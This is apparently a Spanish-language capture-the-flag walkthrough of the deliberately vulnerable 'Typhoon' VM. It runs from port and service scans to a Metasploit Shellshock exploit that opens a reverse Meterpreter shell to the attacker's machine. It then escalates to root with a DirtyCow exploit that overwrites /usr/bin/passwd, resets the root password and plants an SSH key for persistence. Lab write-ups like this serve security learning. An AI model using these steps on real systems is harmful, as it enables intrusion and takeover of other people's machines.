Realizamos un primer escaneo de todos los puertos abiertos en la VM de destino:

	root@kali:~# nmap -p- 172.31.255.126
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-14 21:24 CET
	Nmap scan report for 172.31.255.126
	Host is up (0.00060s latency).
	Not shown: 65511 closed ports
	PORT      STATE SERVICE
	21/tcp    open  ftp
	22/tcp    open  ssh
	25/tcp    open  smtp
	53/tcp    open  domain
	80/tcp    open  http
	110/tcp   open  pop3
	111/tcp   open  rpcbind
	139/tcp   open  netbios-ssn
	143/tcp   open  imap
	445/tcp   open  microsoft-ds
	631/tcp   open  ipp
	993/tcp   open  imaps
	995/tcp   open  pop3s
	2049/tcp  open  nfs
	3306/tcp  open  mysql
	5432/tcp  open  postgresql
	6379/tcp  open  redis
	8080/tcp  open  http-proxy
	27017/tcp open  mongod
	46601/tcp open  unknown
	46700/tcp open  unknown
	48585/tcp open  unknown
	49518/tcp open  unknown
	52874/tcp open  unknown
	MAC Address: 08:00:27:41:42:3D (Oracle VirtualBox virtual NIC)

Ahora para que ejecute los scripts por defecto:

	root@kali:~# nmap -A 172.31.255.126
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-14 21:24 CET
	Nmap scan report for 172.31.255.126
	Host is up (0.00044s latency).
	Not shown: 983 closed ports
	PORT     STATE SERVICE     VERSION
	21/tcp   open  ftp         vsftpd 3.0.2
	|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
	| ftp-syst: 
	|   STAT: 
	| FTP server status:
	|      Connected to 172.31.255.141
	|      Logged in as ftp
	|      TYPE: ASCII
	|      No session bandwidth limit
	|      Session timeout in seconds is 300
	|      Control connection is plain text
	|      Data connections will be plain text
	|      At session startup, client count was 2
	|      vsFTPd 3.0.2 - secure, fast, stable
	|_End of status
	22/tcp   open  ssh         OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
	| ssh-hostkey: 
	|   1024 02:df:b3:1b:01:dc:5e:fd:f9:96:d7:5b:b7:d6:7b:f9 (DSA)
	|   2048 de:af:76:27:90:2a:8f:cf:0b:2f:22:f8:42:36:07:dd (RSA)
	|   256 70:ae:36:6c:42:7d:ed:1b:c0:40:fc:2d:00:8d:87:11 (ECDSA)
	|_  256 bb:ce:f2:98:64:f7:8f:ae:f0:dd:3c:23:3b:a6:0f:61 (ED25519)
	25/tcp   open  smtp        Postfix smtpd
	|_smtp-commands: typhoon, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, 
	|_ssl-date: TLS randomness does not represent time
	53/tcp   open  domain      ISC BIND 9.9.5-3 (Ubuntu Linux)
	| dns-nsid: 
	|_  bind.version: 9.9.5-3-Ubuntu
	80/tcp   open  http        Apache httpd 2.4.7 ((Ubuntu))
	| http-robots.txt: 1 disallowed entry 
	|_/mongoadmin/
	|_http-server-header: Apache/2.4.7 (Ubuntu)
	|_http-title: Typhoon Vulnerable VM by PRISMA CSI
	110/tcp  open  pop3?
	|_ssl-date: TLS randomness does not represent time
	111/tcp  open  rpcbind     2-4 (RPC #100000)
	| rpcinfo: 
	|   program version   port/proto  service
	|   100000  2,3,4        111/tcp  rpcbind
	|   100000  2,3,4        111/udp  rpcbind
	|   100003  2,3,4       2049/tcp  nfs
	|   100003  2,3,4       2049/udp  nfs
	|   100005  1,2,3      49518/tcp  mountd
	|   100005  1,2,3      52125/udp  mountd
	|   100021  1,3,4      46700/tcp  nlockmgr
	|   100021  1,3,4      54105/udp  nlockmgr
	|   100024  1          46601/tcp  status
	|   100024  1          47726/udp  status
	|   100227  2,3         2049/tcp  nfs_acl
	|_  100227  2,3         2049/udp  nfs_acl
	139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
	143/tcp  open  imap        Dovecot imapd
	445/tcp  open  netbios-ssn Samba smbd 4.1.6-Ubuntu (workgroup: WORKGROUP)
	631/tcp  open  ipp         CUPS 1.7
	| http-methods: 
	|_  Potentially risky methods: PUT
	| http-robots.txt: 1 disallowed entry 
	|_/
	|_http-server-header: CUPS/1.7 IPP/2.1
	|_http-title: Home - CUPS 1.7.2
	993/tcp  open  ssl/imaps?
	995/tcp  open  ssl/pop3s?
	2049/tcp open  nfs_acl     2-3 (RPC #100227)
	3306/tcp open  mysql       MySQL (unauthorized)
	5432/tcp open  postgresql  PostgreSQL DB 9.3.3 - 9.3.5
	|_ssl-date: TLS randomness does not represent time
	8080/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
	| http-methods: 
	|_  Potentially risky methods: PUT DELETE
	|_http-open-proxy: Proxy might be redirecting requests
	|_http-server-header: Apache-Coyote/1.1
	|_http-title: Apache Tomcat
	MAC Address: 08:00:27:41:42:3D (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: Hosts:  typhoon, TYPHOON; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

	Host script results:
	|_clock-skew: mean: -39m59s, deviation: 1h09m16s, median: 0s
	|_nbstat: NetBIOS name: TYPHOON, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
	| smb-os-discovery: 
	|   OS: Unix (Samba 4.1.6-Ubuntu)
	|   Computer name: typhoon
	|   NetBIOS computer name: TYPHOON\x00
	|   Domain name: local
	|   FQDN: typhoon.local
	|_  System time: 2018-11-14T22:27:24+02:00
	| smb-security-mode: 
	|   account_used: guest
	|   authentication_level: user
	|   challenge_response: supported
	|_  message_signing: disabled (dangerous, but default)
	| smb2-security-mode: 
	|   2.02: 
	|_    Message signing enabled but not required
	| smb2-time: 
	|   date: 2018-11-14 21:27:25
	|_  start_date: N/A

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.44 ms 172.31.255.126

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 303.49 seconds

Tiene abierto el snmp con la comunity public:

	root@kali:~# snmpwalk -c public -v 1 172.31.255.126
	iso.3.6.1.2.1.1.1.0 = STRING: "Linux typhoon.local 3.13.0-32-generic #57-Ubuntu SMP Tue Jul 15 03:51:08 UTC 2014 x86_64"
	iso.3.6.1.2.1.1.2.0 = OID: iso.3.6.1.4.1.8072.3.2.10
	iso.3.6.1.2.1.1.3.0 = Timeticks: (1748768) 4:51:27.68
	iso.3.6.1.2.1.1.4.0 = STRING: "Me <me@example.org>"
	iso.3.6.1.2.1.1.5.0 = STRING: "typhoon.local"
	iso.3.6.1.2.1.1.6.0 = STRING: "Sitting on the Dock of the Bay"
	iso.3.6.1.2.1.1.7.0 = INTEGER: 72
	iso.3.6.1.2.1.1.8.0 = Timeticks: (2) 0:00:00.02
	iso.3.6.1.2.1.1.9.1.2.1 = OID: iso.3.6.1.6.3.11.3.1.1
	iso.3.6.1.2.1.1.9.1.2.2 = OID: iso.3.6.1.6.3.15.2.1.1
	iso.3.6.1.2.1.1.9.1.2.3 = OID: iso.3.6.1.6.3.10.3.1.1
	iso.3.6.1.2.1.1.9.1.2.4 = OID: iso.3.6.1.6.3.1
	iso.3.6.1.2.1.1.9.1.2.5 = OID: iso.3.6.1.2.1.49
	iso.3.6.1.2.1.1.9.1.2.6 = OID: iso.3.6.1.2.1.4
	iso.3.6.1.2.1.1.9.1.2.7 = OID: iso.3.6.1.2.1.50
	iso.3.6.1.2.1.1.9.1.2.8 = OID: iso.3.6.1.6.3.16.2.2.1
	iso.3.6.1.2.1.1.9.1.2.9 = OID: iso.3.6.1.6.3.13.3.1.3
	iso.3.6.1.2.1.1.9.1.2.10 = OID: iso.3.6.1.2.1.92
	iso.3.6.1.2.1.1.9.1.3.1 = STRING: "The MIB for Message Processing and Dispatching."
	iso.3.6.1.2.1.1.9.1.3.2 = STRING: "The management information definitions for the SNMP User-based Security Model."
	iso.3.6.1.2.1.1.9.1.3.3 = STRING: "The SNMP Management Architecture MIB."
	iso.3.6.1.2.1.1.9.1.3.4 = STRING: "The MIB module for SNMPv2 entities"
	iso.3.6.1.2.1.1.9.1.3.5 = STRING: "The MIB module for managing TCP implementations"
	iso.3.6.1.2.1.1.9.1.3.6 = STRING: "The MIB module for managing IP and ICMP implementations"
	iso.3.6.1.2.1.1.9.1.3.7 = STRING: "The MIB module for managing UDP implementations"
	iso.3.6.1.2.1.1.9.1.3.8 = STRING: "View-based Access Control Model for SNMP."
	iso.3.6.1.2.1.1.9.1.3.9 = STRING: "The MIB modules for managing SNMP Notification, plus filtering."
	iso.3.6.1.2.1.1.9.1.3.10 = STRING: "The MIB module for logging SNMP Notifications."
	iso.3.6.1.2.1.1.9.1.4.1 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.2 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.3 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.4 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.5 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.6 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.7 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.8 = Timeticks: (1) 0:00:00.01
	iso.3.6.1.2.1.1.9.1.4.9 = Timeticks: (2) 0:00:00.02
	iso.3.6.1.2.1.1.9.1.4.10 = Timeticks: (2) 0:00:00.02
	iso.3.6.1.2.1.25.1.1.0 = Timeticks: (1750968) 4:51:49.68
	iso.3.6.1.2.1.25.1.2.0 = Hex-STRING: 07 E2 0B 0F 03 0D 21 00 2B 02 00 
	iso.3.6.1.2.1.25.1.3.0 = INTEGER: 393216
	iso.3.6.1.2.1.25.1.4.0 = STRING: "BOOT_IMAGE=/vmlinuz-3.13.0-32-generic root=/dev/mapper/typhoon--vg-root ro"
	iso.3.6.1.2.1.25.1.5.0 = Gauge32: 1
	iso.3.6.1.2.1.25.1.6.0 = Gauge32: 127
	iso.3.6.1.2.1.25.1.7.0 = INTEGER: 0
	End of MIB


El usuario anonimo de FTP se encuentra habilitado, pero no podemos escribir y tampoco vemos ningun archivo si listamos el directorio:

	ftp> mkdir test
	550 Permission denied.
	ftp> ls
	200 PORT command successful. Consider using PASV.
	150 Here comes the directory listing.
	226 Directory send OK.
	ftp> 

Con nikto nos aparece que es vulnerable al /cgi-bin/test.sh y que también tenemos un phpmyadmin:

	root@kali:~# nikto -C all --host  http://172.31.255.126/
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.126
	+ Target Hostname:    172.31.255.126
	+ Target Port:        80
	+ Start Time:         2018-11-14 21:37:57 (GMT1)
	---------------------------------------------------------------------------
	+ Server: Apache/2.4.7 (Ubuntu)
	+ Server leaks inodes via ETags, header found with file /, fields: 0xdc9 0x578fef1e684d5 
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ Retrieved x-powered-by header: PHP/5.5.9-1ubuntu4.26
	+ Cookie PHPSESSID created without the httponly flag
	+ Entry '/mongoadmin/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ "robots.txt" contains 1 entry which should be manually viewed.
	+ Apache/2.4.7 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also current.
	+ Uncommon header 'nikto-added-cve-2014-6278' found, with contents: true
	+ OSVDB-112004: /cgi-bin/test.sh: Site appears vulnerable to the 'shellshock' vulnerability (http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271).
	+ OSVDB-112004: /cgi-bin/test.sh: Site appears vulnerable to the 'shellshock' vulnerability (http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6278).
	+ Allowed HTTP Methods: GET, HEAD, POST, OPTIONS 
	+ Uncommon header 'x-ob_mode' found, with contents: 0
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ OSVDB-3092: /cms/: This might be interesting...
	+ /phpmyadmin/: phpMyAdmin directory found
	+ 26319 requests: 0 error(s) and 17 item(s) reported on remote host
	+ End Time:           2018-11-14 21:38:41 (GMT1) (44 seconds)
	---------------------------------------------------------------------------


Vamos a ejecutar el exploit para cgi, con msfconsole ejecutamos el exploit:

	msf > use exploit/multi/http/apache_mod_cgi_bash_env_exec
	msf exploit(multi/http/apache_mod_cgi_bash_env_exec) > set RHOST 172.31.255.126
	RHOST => 172.31.255.126
	msf exploit(multi/http/apache_mod_cgi_bash_env_exec) > set TARGETURI http://172.31.255.126/cgi-bin/test.sh
	TARGETURI => http://172.31.255.126/cgi-bin/test.sh
	msf exploit(multi/http/apache_mod_cgi_bash_env_exec) > exploit
	[*] Started reverse TCP handler on 172.31.255.141:4444 
	[*] Command Stager progress - 100.46% done (1097/1092 bytes)
	[*] Sending stage (861480 bytes) to 172.31.255.126
	[*] Meterpreter session 1 opened (172.31.255.141:4444 -> 172.31.255.126:55674) at 2018-11-14 21:44:43 +0100

Ahora abrimos una shell:

	meterpreter > shell
	Process 2920 created.
	Channel 1 created.
	ls
	test.sh
	id
	uid=33(www-data) gid=33(www-data) groups=33(www-data)
	python -c 'import pty;pty.spawn("/bin/bash")'
	www-data@typhoon:/usr/lib/cgi-bin$ 

El binario vim tiene permisos de SUID:

	www-data@typhoon:/usr/lib/cgi-bin$ find / -perm -u=s -type f 2>/dev/null
	find / -perm -u=s -type f 2>/dev/null
	/usr/sbin/uuidd
	/usr/sbin/pppd
	/usr/bin/head
	/usr/bin/newgrp
	/usr/bin/chsh
	/usr/bin/lppasswd
	/usr/bin/pkexec
	/usr/bin/chfn
	/usr/bin/at
	/usr/bin/gpasswd
	/usr/bin/passwd
	/usr/bin/mtr
	/usr/bin/sudo
	/usr/bin/procmail
	/usr/bin/vim.basic
	/usr/bin/traceroute6.iputils
	/usr/lib/pt_chown
	/usr/lib/openssh/ssh-keysign
	/usr/lib/authbind/helper
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/eject/dmcrypt-get-device
	/sbin/mount.cifs
	/sbin/mount.nfs
	/bin/fusermount
	/bin/ping6
	/bin/mount
	/bin/ping
	/bin/su
	/bin/umount

Encontramos otra flag:

	bash-4.3$ ls -liath /home/admin/.ssh
	ls -liath /home/admin/.ssh
	total 12K
	917516 drwxr-xr-x 4 admin admin 4.0K Nov 14 23:00 ..
	917527 drwxr-xr-x 2 root  root  4.0K Oct 25 19:51 .
	932596 -rw-r--r-- 1 admin admin   42 Oct 24 14:01 secr3t
	bash-4.3$ cat /home/admin/.ssh/secr3t
	cat /home/admin/.ssh/secr3t
	<h0h0h0>

	ph00n_typ_p0st_flag!

	</h0h0h0>
	bash-4.3$ 

Ejecutamos kernelpop con el exploit de dirtycow:

	<nelpop-master$ python kernelpop.py -e CVE20165195_64                        

	##########################
	#  welcome to kernelpop  #
	#                        #
	# let's pop some kernels #
	##########################

	[*] attempting to perform exploitation with exploit CVE20165195_64
		[*] stabilizing exploit:
			`echo 0 > /proc/sys/vm/dirty_writeback_centisecs`
	Would you like to run exploit CVE20165195_64 on this system? (y/n): y
	y
		[*] writing the exploit source to disk (/tmp/CVE20165195_64.c)
		[*] compiling exploit CVE20165195_64 to /tmp/CVE20165195_64
		[*] gcc /tmp/CVE20165195_64.c -o /tmp/CVE20165195_64 -pthread
		[+] compilation successful!
		[*] performing exploitation of CVE20165195_64
	DirtyCow root privilege escalation
	Backing up /usr/bin/passwd to /tmp/bak
	Size of binary: 47032
	Racing, this may take a while..
	/usr/bin/passwd overwritten
	Popping root shell.
	Don't forget to restore /tmp/bak
	thread stopped
	thread stopped

Estabilizamos el sistema, si no, el sistema se reiniciara con un kernel panic:

	root@typhoon:/var/www/html/kernelpop-master# echo 0 > /proc/sys/vm/dirty_writeback_centisecs

Ahora ya somos root:

	root@typhoon:/var/www/html/kernelpop-master# id
	id
	uid=0(root) gid=33(www-data) groups=0(root),33(www-data)


Encontramos la flag en el root:

	root@typhoon:/root# cat root-flag
	cat root-flag
	<Congrats!>

	Typhoon_r00t3r!

	</Congrats!>

Ahora vamos a cambiar el password del usuario root. Para eso volvemos a copiar el binario passwd a /usr/bin/:

	 cp /tmp/bak /usr/bin/passwd

Ahora ejecutamos el cambio de password de root:

	root@typhoon:/root# passwd	
	passwd
	Enter new UNIX password: 1234

Ahora abrimos una sesión SSH con typhoon:

	echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCoj4wKvDUX1MpL2ZzCD26ibgov+xXNAV4wYeRNAiBEbbRgJtdBDApxsqwQ5Iuc0ksmsWBp71fAho5nPtubkyWdYPwywVdIFHatMyDRjbfQxZT4F2PvqabU8yG1TAmZ6gr5eDaMB+uZ0fngMSeUri9wpKc6ZPpo96XYVjG6J5NhlpOtLFMMHa4Q+hB5qnwFs0L3lA+FU8LUBC1Ok8G0aw8F55u+6X8ZfHLx631ewI8SxYZVdTd9Fyfg0HGldponFxsheJZNPTjGZymH+hTOFSMZKe/8SIuw8o0//YlULbjSd9uxPTCeJSLy8AroOGsloyl5qjPYYe+5SuAP9NicdPJP root@kali" > /home/typhoon/authorized_keys

Accedemos por ssh y accedemos a root con el password que hemos modificado anteriormente:

	typhoon@typhoon:~$ su -
	Password: 
	root@typhoon:~# 

En la home de typhoon encontramos otra flag:

	root@typhoon:/home/typhoon# cat .bash_history 
	<typtyp>
	Typh00000n_b4sh_f14g
	</typtyp>
	exit


